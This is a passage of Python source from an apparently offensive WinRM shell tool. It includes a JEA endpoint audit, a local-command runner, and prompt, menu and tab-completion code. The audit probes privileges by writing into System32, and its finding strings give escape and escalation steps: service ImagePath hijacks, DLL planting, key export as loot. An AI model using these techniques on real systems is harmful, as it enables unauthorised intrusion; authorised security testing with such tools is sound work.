    admin-equivalent can create a file under %WINDIR%\\System32 (the ACL denies write
    to non-admins; WRP only blocks *modifying* existing Windows files, not new ones).

    Copies a tiny world-readable file (drivers\\etc\\hosts) into System32 with a random
    name; success => admin/SYSTEM, Access-Denied => not admin. Best-effort cleanup
    (Remove-Item may be hidden -- then a tiny .tmp is left, reported by the caller).
    Returns True / False / None (couldn't test). Never raises.
    """
    src = "C:\\Windows\\System32\\drivers\\etc\\hosts"
    dst = "C:\\Windows\\System32\\dwr_priv_" + _rand_token() + ".tmp"
    try:
        c = PowerShell(r_pool)
        (c.add_cmdlet("Copy-Item").add_parameter("LiteralPath", src)
           .add_parameter("Destination", dst).add_parameter("Force", True)
           .add_parameter("ErrorAction", "Stop"))
        c.invoke()
    except (WSManFaultError, WinRMTransportError):
        return None
    except Exception:  # noqa: BLE001
        return None
    if c.had_errors:
        return False  # Access Denied writing System32 -> not an admin
    _remove_paths(r_pool, [dst])  # best-effort (Remove-Item may not be visible)
    return True


def audit_jea(r_pool: RunspacePool, configuration_name: typing.Optional[str]) -> dict:
    """
    Security assessment of the current (JEA/constrained) endpoint. Enumerates
    what the role exposes (cmdlets/functions/aliases/providers/external
    commands), resolves the run-as identity and its privilege, and cross-refs
    everything against Microsoft's documented JEA escape vectors to produce
    severity-scored findings and a list of usable breakout techniques.

    Everything is best-effort: probes a hardened role blocks just come back
    empty rather than aborting the audit.
    """
    language_mode = detect_language_mode(r_pool)
    cmdlets = _enum_names(r_pool, "Get-Command", "Cmdlet")
    functions = _enum_names(r_pool, "Get-Command", "Function")
    aliases = _enum_aliases(r_pool)  # [(alias, target)], resolved
    # Get-PSProvider stringifies to the fully-qualified name
    # (Microsoft.PowerShell.Core\FileSystem) -- keep just the leaf so the
    # provider findings match and the facts panel stays readable.
    providers = [p.rsplit("\\", 1)[-1] for p in _enum_names(r_pool, "Get-PSProvider")]
    applications = _enum_names(r_pool, "Get-Command", "Application")

    identity = _probe_str(
        r_pool, "[System.Security.Principal.WindowsIdentity]::GetCurrent().Name"
    )
    # In Constrained/NoLanguage the .NET probe is blocked -- fall back to the
    # whoami external command if the role leaves it visible (structured call).
    if not identity and "whoami" in {a.lower() for a in applications}:
        identity = _probe_app(r_pool, "whoami")
    is_admin = _probe_str(
        r_pool,
        "([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]"
        "::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)",
    )
    is_admin = (is_admin or "").strip().lower() == "true"
    idl = (identity or "")
    is_system = idl.upper().endswith("\\SYSTEM") or idl.upper() == "SYSTEM"
    is_virtual = "WinRM Virtual Users" in idl or "WinRM_VA_" in idl

    # Everything the role makes runnable: cmdlets + functions + each alias's
    # RESOLVED target (so an alias to a hidden dangerous cmdlet still counts).
    visible = set(cmdlets) | set(functions)
    for alias_name, target in aliases:
        if target:
            visible.add(target)
        else:  # unresolved -> fall back to the static known-alias map
            t = _DANGEROUS_ALIASES.get(alias_name.lower())
            if t:
                visible.add(t)

    # When the .NET/whoami identity probes were BLOCKED (locked NoLanguage) so
    # privilege is unknown, but a write cmdlet is exposed, CONFIRM admin behaviourally
    # by test-writing into %WINDIR%\System32 -- turning an unconfirmable privilege into
    # a confirmed one so arbitrary-write reads critical instead of high. Only runs when
    # it would change the answer (privilege unknown + a write primitive present).
    admin_via_write = False
    if (not is_admin and not is_system and not is_virtual and not identity
            and (_FILE_WRITE_CMDS & visible)):
        if _confirm_admin_via_write(r_pool) is True:
            is_admin = True
            admin_via_write = True

    findings = []

    def add(severity, subject, why, how="-"):
        findings.append(
            {"severity": severity, "subject": subject, "why": why, "how": how}
        )

    # What ONE-CLICK code-exec this endpoint ACTUALLY grants right now. Computed up
    # front so the LanguageMode finding reflects a CONFIRMED route (or its absence),
    # instead of asserting a WMI/CIM/reconnect path that may not exist here.
    writable_copyitem = _pick_writable_copyitem(_enum_app_paths(r_pool))
    bypasses = available_bypasses(language_mode, visible, set(applications))
    if writable_copyitem is None:  # copyitem needs a genuinely OVERWRITABLE target
        bypasses = [(k, d) for (k, d) in bypasses if k != "copyitem"]
    has_bypass = bool(bypasses)

    def _route(name):
        if name == "runspace":
            return "unrestrict"
        if name == "conf":
            return "unrestrict -m conf   (persistent, no spawn primitive needed)"
        if name == "process":
            return "runjail -m process   (or unrestrict)"
        return "runjail   (auto-picks -m {})".format(name)

    best_route = _route(bypasses[0][0]) if has_bypass else None

    # Aliases that resolve to a dangerous/escape cmdlet (even a hidden one). File-
    # write aliases are folded into the single "Arbitrary file WRITE" finding below.
    for alias_name, target in aliases:
        resolved = target or _DANGEROUS_ALIASES.get(alias_name.lower(), "")
        entry = _JEA_DANGEROUS_CMDS.get(resolved)
        if not entry or resolved in _FILE_WRITE_CMDS:
            continue
        sev, _why, _how, modes = entry
        if language_mode and language_mode not in modes:
            continue  # the alias reaches it, but this LanguageMode blocks it anyway
        add(sev, f"Alias {alias_name} -> {resolved}",
            f"a visible alias reaches the dangerous cmdlet {resolved}",
            f"call it as '{alias_name}' (see the {resolved} finding)")

    # LanguageMode: only FullLanguage is a finding in itself (a JEA endpoint that
    # leaves the language wide open is a real misconfig -- arbitrary .NET, no cmdlet
    # needed). Constrained/NoLanguage are the EXPECTED baseline, not findings: the
    # facts panel already shows the mode and the breakout table shows the routes (incl.
    # 'conf'), so surfacing "you are in NoLanguage" would be redundant noise.
    if language_mode == "FullLanguage":
        add("critical", "LanguageMode = FullLanguage",
            "arbitrary .NET works -- a full runspace/process breakout needs no cmdlet at all",
            best_route or "unrestrict / runjail")

    # Run-as privilege
    priv_admin = is_system or is_admin or is_virtual
    if is_system:
        add("critical", f"Run-as is SYSTEM ({identity})",
            "any code execution here is a full host compromise", "-")
    elif is_admin:
        label = identity or "identity hidden, confirmed by write-test"
        why = "any code execution runs with admin rights"
        if admin_via_write:
            why += " -- CONFIRMED behaviourally: the run-as can create a file under " \
                   "%WINDIR%\\System32 (only admins/SYSTEM can)"
        add("high", f"Run-as is a local administrator ({label})", why, "-")
    elif is_virtual:
        add("info", f"Run-as is a WinRM virtual account ({identity})",
            "default virtual accounts are local admins unless RunAsVirtualAccountGroups limits them",
            "-")

    # Arbitrary file WRITE -- the strongest thing a JEA role commonly leaks. As an
    # admin/SYSTEM run-as this is NOT just "drop a payload": overwrite a service/task
    # EXE, plant a search-order hijack DLL, rewrite a privileged app's CONFIG (add an
    # admin, repoint a path), or drop an exe/script/.lnk into Startup -> code exec as
    # that context (often SYSTEM) on the next run/reboot/reload; the same primitive
    # also READS protected files (copy to exfil).
    write_cmds = sorted(_FILE_WRITE_CMDS & visible)
    if write_cmds:
        who = "SYSTEM" if is_system else ("a local admin" if (is_admin or is_virtual)
                                          else "the run-as user")
        sev = "critical" if priv_admin else "high"
        add(sev, "Arbitrary file WRITE as {} ({})".format(who, ", ".join(write_cmds)),
            "write ANY file the run-as can reach -> the tool weaponises this directly by "
            "rewriting the JEA role config (unrestrict -m conf). Manually it also means: "
            "overwrite a service/task EXE, plant a hijack DLL, rewrite an app's config "
            "(add an admin), or drop into Startup -> code exec as {} on the next start / "
            "reboot / reload; the same primitive READS protected files (exfil).".format(who),
            "unrestrict -m conf   (one-click escalation via the role config); or manually "
            "{0} <payload> '<privileged path>' then trigger it".format(write_cmds[0]))

    # Registry WRITE (Run keys / service ImagePath) -- escalation + persistence.
    reg_cmds = sorted(_REG_WRITE_CMDS & visible)
    if reg_cmds:
        add("high" if priv_admin else "medium",
            "Registry WRITE ({})".format(", ".join(reg_cmds)),
            "write autoruns / service config -> point a Run key or a service "
            "ImagePath at your payload; runs on next logon / service start",
            "{} 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\<svc>' ImagePath '<payload>'".format(reg_cmds[0]))

    # Dangerous visible commands. Skipped: file/registry writes (consolidated above)
    # and anything the CURRENT LanguageMode blocks (needs the parser / FullLanguage) --
    # those aren't real findings here, so they're rolled into one info line instead of
    # a wall of false CRITICALs.
    _write_all = _FILE_WRITE_CMDS | _REG_WRITE_CMDS
    blocked = []
    for cmd, (sev, why, how, modes) in _JEA_DANGEROUS_CMDS.items():
        if cmd not in visible or cmd in _write_all:
            continue
        if language_mode and language_mode not in modes:
            blocked.append(cmd)
            continue
        add(sev, f"Visible command: {cmd}", why, how)
    if blocked and language_mode:
        add("info", "{} more visible cmdlet(s) that {} blocks".format(
            len(blocked), language_mode),
            "visible but not usable in this LanguageMode (need the parser / FullLanguage): "
            + ", ".join(sorted(blocked)),
            "re-check after escaping to FullLanguage")

    # Providers. A visible provider is only an *escape* if a matching write cmdlet
    # is also exposed -- otherwise it's read-only loot (still worth noting, but not
    # a JEA breakout). Once you have any code-exec (runjail/unrestrict, which this
    # tool provides), you get the full filesystem/registry/cert store anyway. The
    # WRITE escalation is already the 'Arbitrary file WRITE' finding above.
    has_write = bool(_write_all & visible)
    for p in providers:
        if p == "FileSystem":
            if not has_write:
                add("low", "FileSystem provider is visible (read-only)",
                    "no write cmdlet exposed -> file READ only (loot: configs, "
                    ".psrc/.pssc role files, secrets), not a standalone escape",
                    "Get-Content <path> ; full FS access after runjail/unrestrict")
        elif p == "Certificate":
            add("high", "Certificate provider is visible",
                "LOOT (not a standalone escape): exportable stored PRIVATE KEYS",
                "after runjail/unrestrict: dir Cert:\\ -Recurse ; export the keys")
        elif p == "Registry":
            # Registry WRITE is already the dedicated finding above; here just note
            # the READ-only loot case so we don't double-report.
            if not (_REG_WRITE_CMDS & visible):
                add("low", "Registry provider is visible (read-only)",
                    "registry READ (service config, autoruns, stored secrets) -- "
                    "loot, not a standalone escape",
                    "-")

    # External commands (VisibleExternalCommands). Map each to the ACTUAL tool
    # technique that abuses it, so a finding always points at something runjail
    # can do: a shell -> externalcmd, a code-exec LOLBin -> lolbin, any other
    # (overwritable) exe -> copyitem.
    _shell_bases = {"cmd.exe", "powershell.exe", "pwsh.exe"}
    for app in applications:
        base = str(app).rsplit("\\", 1)[-1].lower()
        if base in _shell_bases:
            add("critical", f"VisibleExternalCommand: {app}",
                "a shell as an allowed external command is a full escape regardless "
                "of LanguageMode (external commands aren't gated)",
                "runjail -m externalcmd <cmd>")
        elif base in _LOLBIN_ALL:
            add("critical", f"VisibleExternalCommand (LOLBin): {app}",
                "an allowed code-exec LOLBin -- argument-injection or a dropped script "
                "payload spawns anything, regardless of LanguageMode",
                "runjail -m lolbin <cmd>")
        else:
            add("high", f"VisibleExternalCommand: {app}",
                "an allowed exe can be overwritten with cmd.exe (run-as is admin) "
                "to turn the allowlisted name into a shell",
                "runjail -m copyitem <cmd>")

    # Alternate/default session-configuration bypass (async.sg / SINCON). Instead of
    # ASSERTING it (the old false HIGH), we TEST it: open each built-in default config
    # on the same transport and report a CONFIRMED bypass -- or a confirmed negative.
    cfg = configuration_name or "Microsoft.PowerShell"
    if cfg.lower() != "microsoft.powershell":
        probes = _probe_default_endpoints(r_pool, cfg)
        reachable = [p for p in probes if p["reachable"]]
        if reachable:
            for p in reachable:
                lm = p["language_mode"] or "FullLanguage"
                where = p["identity"] or "your account"
                if p["is_admin"]:
                    add("critical", "Default endpoint REACHABLE + admin: {}".format(p["config"]),
                        "CONFIRMED: connecting to '{}' works and you are a LOCAL ADMIN there "
                        "({}, {}) -- a full bypass of this JEA endpoint".format(
                            p["config"], where, lm),
                        "reconnect: -N {}".format(p["config"]))
                elif priv_admin:
                    # Reachable but LESS privileged than the JEA run-as (operator caveat).
                    add("high", "Default endpoint REACHABLE (non-admin): {}".format(p["config"]),
                        "CONFIRMED: '{}' accepts you as {} ({}) -- escapes this endpoint's "
                        "language/command restriction, but with LESS privilege than the admin "
                        "run-as here; use it for an unconstrained shell, keep THIS session for "
                        "admin actions".format(p["config"], where, lm),
                        "reconnect: -N {}".format(p["config"]))
                else:
                    add("high", "Default endpoint REACHABLE: {}".format(p["config"]),
                        "CONFIRMED: '{}' accepts you as {} ({}) -- an unconstrained shell that "
                        "bypasses this JEA config entirely".format(p["config"], where, lm),
                        "reconnect: -N {}".format(p["config"]))
        else:
            add("info", "Default endpoints not reachable (tested)",
                "tested the built-in default session configs ({}) on this connection -- "
                "none accepted it, so that common JEA bypass is closed here".format(
                    ", ".join(_DEFAULT_ENDPOINTS)),
                "-")

    findings.sort(key=lambda f: _SEVERITY_RANK.get(f["severity"], 9))

    # Names the UI should highlight as dangerous (visible cmdlets/functions and
    # the resolved target of any visible alias that is an escape cmdlet).
    dangerous = {c for c in cmdlets if c in _JEA_DANGEROUS_CMDS}
    dangerous |= {f for f in functions if f in _JEA_DANGEROUS_CMDS}
    dangerous_aliases = {a for a, t in aliases
                         if (t or _DANGEROUS_ALIASES.get(a.lower(), "")) in _JEA_DANGEROUS_CMDS}

    return {
        "configuration_name": configuration_name or "Microsoft.PowerShell",
        "language_mode": language_mode,
        "identity": identity,
        "is_admin": is_admin,
        "is_system": is_system,
        "is_virtual": is_virtual,
        "cmdlets": cmdlets,
        "functions": functions,
        "aliases": aliases,  # [(alias, target)]
        "providers": providers,
        "applications": applications,
        "dangerous": dangerous,
        "dangerous_aliases": dangerous_aliases,
        "cmdlet_count": len(cmdlets),
        "function_count": len(functions),
        "alias_count": len(aliases),
        "findings": findings,
        "bypasses": bypasses,
        "breakout_possible": bool(bypasses) if language_mode is not None else None,
    }


def run_local_command(command: str) -> None:
    """
    Runs `command` on the operator's *local* machine (triggered by a leading
    '!' at the prompt), streaming stdout/stderr, without leaving the remote
    shell. Handy for quick local lookups (ls, cat loot, nc listener, ...)
    mid-session, mirroring the original evil-winrm's '!' behaviour.
    """
    command = command.strip()
    if not command:
        ui.err("Usage: !<local_command>  (e.g. !ls, !cat loot.txt)")
        return
    log.info("Running local command: {}".format(command))
    try:
        completed = subprocess.run(command, shell=True)
        if completed.returncode != 0:
            ui.hint(f"local command exited with code {completed.returncode}")
    except Exception as e:  # noqa: BLE001 - surface any spawn/OS error to the user
        ui.err(f"Local command failed: {e}")
        log.error("Local command failed: {}".format(e))


def get_prompt(
    r_pool: RunspacePool,
    is_restricted: bool = False,
    configuration_name: typing.Optional[str] = None,
    unrestricted: bool = False,
    unrestricted_via: typing.Optional[str] = None,
) -> str:
    """Returns the prompt string for the interactive shell."""
    if unrestricted and unrestricted_via and unrestricted_via != "runspace":
        # jailbreak-backed unrestrict: each command is a fresh FullLanguage child.
        # Technique name highlighted (cyan/bold) so it stands out from the red frame.
        tag = (f"{RED}[UNRESTRICTED:{RESET}{CYAN}{BOLD}{unrestricted_via}"
               f"{RESET}{RED}]{RESET} ")
    elif unrestricted:
        tag = f"{RED}[UNRESTRICTED]{RESET} "
    else:
        tag = ""
    # Resolve the working directory from whichever runspace commands actually
    # run in: the nested unrestricted one after a runspace `unrestrict`, otherwise
    # the outer pool. Get-Location is a plain cmdlet call (no scripting), so on the
    # outer pool it works the same under FullLanguage and NoLanguage/JEA. A
    # jailbreak-backed unrestrict has no persistent runspace, so it has no path.
    if unrestricted and unrestricted_via not in (None, "runspace"):
        path = None
    elif unrestricted:
        path = get_unrestricted_location(r_pool)
    else:
        path = get_single_property(r_pool, "Get-Location", {}, "Path")
    # A clean PowerShell-style prompt (no tool name in front of every line),
    # e.g. "PS C:\\Users\\operator> " with the current path highlighted.
    if path is not None:
        return f"{tag}{YELLOW}{BOLD}PS{RESET} {CYAN}{path}{RESET}> "
    if is_restricted:
        # Mirrors the real Enter-PSSession -ConfigurationName UX, which
        # doesn't show a real path either under NoLanguage. The endpoint name is
        # highlighted (magenta) to stand out from the yellow "[ ]: PS" frame,
        # matching the "Config" colour in the connection panel.
        label = configuration_name or "JEA"
        return (
            f"{tag}{YELLOW}{BOLD}[{RESET}{MAGENTA}{BOLD}{label}"
            f"{RESET}{YELLOW}{BOLD}]: PS{RESET}> "
        )
    return f"{tag}{YELLOW}{BOLD}PS{RESET} ?> "  # Fallback prompt


def show_menu(
    is_restricted: bool = False,
    unrestricted: bool = False,
    bypass_info: typing.Optional[dict] = None,
    unrestricted_via: typing.Optional[str] = None,
) -> None:
    """Displays the help menu, showing only what's usable in the current mode."""
    mode = current_shell_mode(is_restricted, unrestricted, unrestricted_via)
    available = []
    unavailable = []
    for name, command in MENU_COMMANDS.items():
        if mode not in command["modes"]:
            if mode == "restricted" and name in _FULL_ONLY_COMMANDS:
                # In a JEA session, make clear these exist but need `unrestrict`.
                unavailable.append((command["syntax"], command["info"]))
            continue
        # `runblind` is only worth showing when you CAN'T runjail (no capturing
        # bypass) but a blind spawn primitive is available -- otherwise it's noise.
        if name == "runblind":
            if not bypass_info or bypass_info.get("runjail") or not bypass_info.get("blind"):
                continue
        # `escalate` upgrades a jailbreak-technique-backed unrestrict to a real
        # persistent runspace -- already-persistent (unrestricted_via=="runspace")
        # means there's nothing left to escalate to, so don't offer it there.
        # (It's re-added below, ONLY for the technique-backed case.)
        if name == "escalate" and unrestricted_via == "runspace":
            continue
        available.append((command["syntax"], command["info"]))
    # A jailbreak-backed unrestrict reads as "restricted" for the file-transfer
    # gating above, but the operator IS unrestricted-for-commands, so surface how
    # to go back (`jail`) -- and `escalate`, since upgrading exactly this state
    # to a real persistent runspace is escalate's whole reason to exist -- even
    # though the menu is otherwise the restricted set.
    if unrestricted and mode == "restricted":
        available.append((MENU_COMMANDS["jail"]["syntax"], MENU_COMMANDS["jail"]["info"]))
        available.append((MENU_COMMANDS["escalate"]["syntax"], MENU_COMMANDS["escalate"]["info"]))
    ui.menu(available, unavailable)


def get_directory_and_partial_name(text: str, sep: str) -> tuple[str, str]:
    """
    Parses the input text to find the directory prefix and the partial name.
    """
    if sep not in ["\\", "/"]:
        raise ValueError("Separator must be either '\\' or '/'")
    # Find the last unquoted slash or backslash
    last_sep_index = text.rfind(sep)
    if last_sep_index == -1:
        # No separator found, the whole text is the partial name in the current directory
        directory_prefix = ""
        partial_name = text
    else:
        split_at = last_sep_index + 1
        directory_prefix = text[:split_at]
        partial_name = text[split_at:]
    return directory_prefix, partial_name


def get_remote_path_suggestions(
    r_pool: RunspacePool,
    directory_prefix: str,
    partial_name: str,
    dirs_only: bool = False,
) -> list[str]:
    """
    Returns a list of remote path suggestions based on the current directory
    and the partial name entered by the user.
    """

    exp = "FullName"
    if not re.match(r"^[a-zA-Z]:", directory_prefix):
        # If the path doesn't start with a drive letter, prepend the current directory
        pwd = get_single_property(r_pool, "Get-Location", {}, "Path")
        if pwd:
            directory_prefix = f"{pwd}\\{directory_prefix}"
        exp = "Name"

    # Built as a direct cmdlet pipeline (not a string-interpolated script) so
    # it works the same under a restricted/JEA session and isn't vulnerable
    # to quoting issues from directory_prefix/partial_name.
    try:
        ps = PowerShell(r_pool)
        ps.add_cmdlet("Get-ChildItem")
        ps.add_parameter("LiteralPath", directory_prefix)
        ps.add_parameter("Filter", f"{partial_name}*")
        ps.add_parameter("Force")
        if dirs_only:
            ps.add_parameter("Attributes", "Directory")
        ps.add_cmdlet("Select-Object").add_parameter("ExpandProperty", exp)
        ps.invoke()
    except (WSManFaultError, WinRMTransportError):
        return []
    if ps.had_errors:
        return []
    return [str(o) for o in ps.output]


def get_remote_command_suggestions(
    r_pool: RunspacePool, command_prefix: str
) -> list[str]:
    """
    Returns a list of remote PowerShell command names (cmdlets/aliases) that start
    with the provided prefix.
    """

    pattern = f"{command_prefix}*" if command_prefix else "*"

    def _names(cmdlet: str) -> list[str]:
        # Direct cmdlet pipeline (no $variables/if-else) so this also works
        # against a restricted/JEA session; Get-Command is one of the
        # cmdlets JEA always exposes regardless of role capabilities.
        try:
            ps = PowerShell(r_pool)
            ps.add_cmdlet(cmdlet).add_parameter("Name", pattern)
            ps.add_cmdlet("Select-Object").add_parameter("ExpandProperty", "Name")
            ps.invoke()
        except (WSManFaultError, WinRMTransportError):
            return []
        if ps.had_errors:
            return []
        return [str(o) for o in ps.output]

    suggestions = _names("Get-Command") or _names("Get-Alias")
    return sorted(set(suggestions))


def get_local_path_suggestions(
    directory_prefix: str, partial_name: str, extension: str = None
) -> list[str]:
    """
    Returns a list of local path suggestions based on path entered by the user.
    Optionally filters files by extension (e.g., ".ps1").
    """
    suggestions = []

    # Expand the tilde to the user's home directory
    home = str(Path.home())

    try:
        entries = Path(directory_prefix).expanduser().iterdir()
        for entry in entries:
            if entry.match(f"{partial_name}*"):
                if entry.is_dir():
                    entry = (
                        f"{entry}{os.sep}"  # Append a trailing slash for directories
                    )
                    if directory_prefix.startswith("~"):
                        # If the directory prefix starts with ~, replace home with ~
                        entry = str(entry).replace(home, "~", 1)
                    suggestions.append(str(entry))
                else:
                    if (extension is None) or (
                        entry.suffix.lower() == extension.lower()
                    ):
                        if directory_prefix.startswith("~"):
                            # If the directory prefix starts with ~, replace home with ~
                            entry = str(entry).replace(home, "~", 1)
                        suggestions.append(str(entry))
    except (FileNotFoundError, NotADirectoryError, PermissionError, OSError):
        # Any unreadable/invalid path just yields no suggestions. (A bare
        # `return` used to live in a `finally` here, which silently swallowed
        # every other exception too -- Python even warns about it.)
        pass
    if extension:
        # Sort suggestions alphabetically, prioritizing those that match the extension
        return sorted(suggestions, key=lambda x: not x.endswith(extension))
    return suggestions


class CommandPathCompleter(Completer):
    """
    Completer for command paths in the interactive shell.
    This completer suggests command names based on the user's input.
    """

    def __init__(
        self,
        get_pool: typing.Callable[[], RunspacePool],
        get_mode: typing.Optional[typing.Callable[[], str]] = None,
        get_unrestricted_technique: typing.Optional[typing.Callable[[], bool]] = None,
    ):
        # Called at completion time (not now) so suggestions always target the
        # CURRENT pool -- escalate()/unrestrict -m conf can swap the shell's
        # r_pool to a brand-new connection mid-session, and a plain attribute
        # captured once here would keep querying the superseded, orphaned one.
        self._get_pool = get_pool
        # Returns the current shell mode ("normal"/"restricted"/"unrestricted")
        # so menu-command suggestions are filtered to what's actually usable
        # right now -- e.g. no `unrestrict`/`runjail`/`jail` in a full session.
        self.get_mode = get_mode
        # current_shell_mode() collapses a jailbreak-technique-backed unrestrict
        # into the same "restricted" bucket as a plain, never-unrestricted JEA
        # session (see current_shell_mode's docstring) -- that's correct for the
        # file-transfer gating it exists for, but it means "restricted" alone
        # can't tell the two apart for jail/escalate. This callable resolves
        # that ambiguity precisely, mirroring the same distinction show_menu()
        # makes with its separate unrestricted/unrestricted_via parameters.
        self.get_unrestricted_technique = get_unrestricted_technique

    @property
    def r_pool(self) -> RunspacePool:
        return self._get_pool()

    def _menu_suggestions(self) -> list[str]:
        """Menu commands offered for the current mode, plus loaded functions."""
        mode = self.get_mode() if self.get_mode else "normal"
        names = [
            name
            for name, cmd in MENU_COMMANDS.items()
            # "!" is a prefix operator, not a typeable command -- don't offer it.
            # "escalate" is handled below instead of here: it should NOT be
            # offered once already a persistent runspace (mode == "unrestricted"
            # implies unrestricted_via == "runspace" -- nothing left to escalate
            # to), only for a technique-backed unrestrict.
            if name not in ("!", "escalate") and mode in cmd["modes"]
        ]
        # See show_menu()'s identical special-case: a jailbreak-technique-backed
        # unrestrict collapses to mode == "restricted" here, but jail/escalate
        # ARE valid in that state.
        if mode == "restricted" and self.get_unrestricted_technique and \
                self.get_unrestricted_technique():
            for extra in ("jail", "escalate"):
                if extra not in names:
                    names.append(extra)
        return names + COMMAND_SUGGESTIONS

    def get_completions(self, document: Document, complete_event):
        dirs_only = False  # Whether to suggest only directories
        text_before_cursor = document.text_before_cursor.lstrip()
        tokens = text_before_cursor.split(maxsplit=1)

        if not tokens:  # Empty input, suggest all commands usable in this mode
            for cmd_sugg in self._menu_suggestions():
                yield Completion(cmd_sugg, start_position=0, display=cmd_sugg)
            return

        command_typed_part = tokens[0]

        # Handle .\name or ./name as first-token paths (run from current remote directory)
        if command_typed_part.startswith(".\\") or command_typed_part.startswith("./"):
            path_being_completed = command_typed_part
            # strip surrounding quotes if any
            if path_being_completed.startswith('"') and path_being_completed.endswith(
                '"'
            ):
                path_being_completed = path_being_completed.strip('"')
            directory_prefix, partial_name = get_directory_and_partial_name(
                path_being_completed, sep="\\"
            )
            suggestions = get_remote_path_suggestions(
                self.r_pool, directory_prefix, partial_name
            )
            for sugg_path in suggestions:
                text_to_insert_in_prompt = ".\\" + sugg_path
                if " " in sugg_path:
                    text_to_insert_in_prompt = f'& ".\\{sugg_path}"'
                yield Completion(
                    text_to_insert_in_prompt,
                    start_position=-len(command_typed_part),
                    display=sugg_path,
                )
            return

        # Case 1: Completing the command name itself
        # There's only one token and no trailing space.
        if len(tokens) == 1 and not text_before_cursor.endswith(" "):
            # User is typing the command, -> "downl"
            seen_commands = set()
            for cmd_sugg in self._menu_suggestions():
                if cmd_sugg.startswith(command_typed_part):
                    seen_commands.add(cmd_sugg.lower())
                    yield Completion(
                        cmd_sugg + " ",  # Full suggested command
                        start_position=-len(
                            command_typed_part
                        ),  # Replace the typed part
                        display=cmd_sugg,
                    )
            remote_cmds = get_remote_command_suggestions(
                self.r_pool, command_typed_part
            )
            lower_prefix = command_typed_part.lower()
            for remote_cmd in remote_cmds:
                cmd_lower = remote_cmd.lower()
                if lower_prefix and not cmd_lower.startswith(lower_prefix):
                    continue
                if cmd_lower in seen_commands:
                    continue
                seen_commands.add(cmd_lower)
                yield Completion(
                    remote_cmd + " ",
                    start_position=-len(command_typed_part),
                    display=remote_cmd,
                )
            return

        # Case 2: Completing a path argument
        path_typed_segment = ""  # What the user has typed for the current path argument
        if len(tokens) == 2:
            path_typed_segment = tokens[1]

        actual_command_name = command_typed_part.strip().lower()

        args = quoted_command_split(path_typed_segment.strip())

        suggestions = []
        current_arg_text_being_completed = ""
        directory_prefix = partial_name = ""

        if actual_command_name == "upload":
            # syntax: upload <local_path> <remote_path>
            num_args_present = len(args)

            if num_args_present == 0:
                # User typed "upload "
                # Completing the 1st argument (local_path), currently empty
                current_arg_text_being_completed = ""
                directory_prefix, partial_name = get_directory_and_partial_name(
                    current_arg_text_being_completed, sep=os.sep
                )
                suggestions = get_local_path_suggestions(directory_prefix, partial_name)
            elif num_args_present == 1:
                # We have one argument part, e.g., "upload arg1" or "upload local_path "
                if path_typed_segment.endswith(" "):
                    # 1st argument (local_path) is complete
                    # Completing the 2nd argument (remote_path), currently empty
                    current_arg_text_being_completed = ""
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        current_arg_text_being_completed, sep="\\"
                    )
                    suggestions = get_remote_path_suggestions(
                        self.r_pool, directory_prefix, partial_name
                    )
                else:
                    # Still completing the 1st argument (local_path), e.g., "upload arg1"
                    current_arg_text_being_completed = path_being_completed = args[0]
                    if path_being_completed.startswith('"'):
                        path_being_completed = current_arg_text_being_completed.strip(
                            '"'
                        )
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        path_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name
                    )
            elif num_args_present == 2:
                #  We have two argument parts
                # e.g., "upload local_path arg2" or "upload local_path remote_path "
                if path_typed_segment.endswith(" "):
                    # 2nd argument (remote_path) is complete. No more suggestions for "upload".
                    pass
                else:
                    # Completing the 2nd argument (remote_path), e.g., "upload local_path arg2"
                    current_arg_text_being_completed = path_being_completed = args[1]
                    if path_being_completed.startswith('"'):
                        path_being_completed = current_arg_text_being_completed.strip(
                            '"'
                        )
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        path_being_completed, sep="\\"
                    )
                    suggestions = get_remote_path_suggestions(
                        self.r_pool, directory_prefix, partial_name
                    )
            else:
                # More than 2 arguments, e.g., "upload local_path remote_path extra_arg"
                pass
        elif actual_command_name == "download":
            # syntax: download <remote_path> <local_path>
            num_args_present = len(args)

            if num_args_present == 0:
                # User typed "download "
                # Completing 1st arg (remote_path), empty
                current_arg_text_being_completed = ""
                directory_prefix, partial_name = get_directory_and_partial_name(
                    current_arg_text_being_completed, sep="\\"
                )
                suggestions = get_remote_path_suggestions(
                    self.r_pool, directory_prefix, partial_name
                )
            elif num_args_present == 1:
                # We have "download arg1" or "download local_path "
                if path_typed_segment.endswith(" "):
                    # First arg (remote_path) is complete. Completing 2nd arg (local_path), empty.
                    current_arg_text_being_completed = ""
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        current_arg_text_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name
                    )
                else:
                    # Still completing 1st arg (remote_path)
                    current_arg_text_being_completed = path_being_completed = args[0]
                    if path_being_completed.startswith('"'):
                        path_being_completed = current_arg_text_being_completed.strip(
                            '"'
                        )
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        path_being_completed, sep="\\"
                    )
                    suggestions = get_remote_path_suggestions(
                        self.r_pool, directory_prefix, partial_name
                    )
            elif num_args_present == 2:
                # We have two argument parts
                # e.g., "download remote_path arg2" or "download remote_path local_path "
                if path_typed_segment.endswith(" "):
                    # 2nd argument (local_path) is complete. No more suggestions for "download".
                    pass
                else:
                    # Completing 2nd arg (local_path)
                    current_arg_text_being_completed = path_being_completed = args[1]
                    if path_being_completed.startswith('"'):
                        path_being_completed = current_arg_text_being_completed.strip(
                            '"'
                        )
                    directory_prefix, partial_name = get_directory_and_partial_name(
                        path_being_completed, sep=os.sep
                    )
                    suggestions = get_local_path_suggestions(
                        directory_prefix, partial_name
                    )
            else:
                # More than 2 arguments, e.g., "download remote_path local_path extra_arg"
                pass
        elif actual_command_name in ["loadps", "runps"]:
            # syntax: loadps <local_path>
            num_args_present = len(args)

            if num_args_present == 0:
                # User typed "loadps "
                # Completing the 1st argument (local_path), currently empty
                current_arg_text_being_completed = ""
                directory_prefix, partial_name = get_directory_and_partial_name(
                    current_arg_text_being_completed, sep=os.sep
                )
                suggestions = get_local_path_suggestions(
                    directory_prefix, partial_name, extension=".ps1"
                )
            elif num_args_present == 1:
                # We have "loadps arg1" or "loadps local_path "
                if path_typed_segment.endswith(" "):
                    # 1st argument (local_path) is complete, currently empty.
                    current_arg_text_being_completed = ""
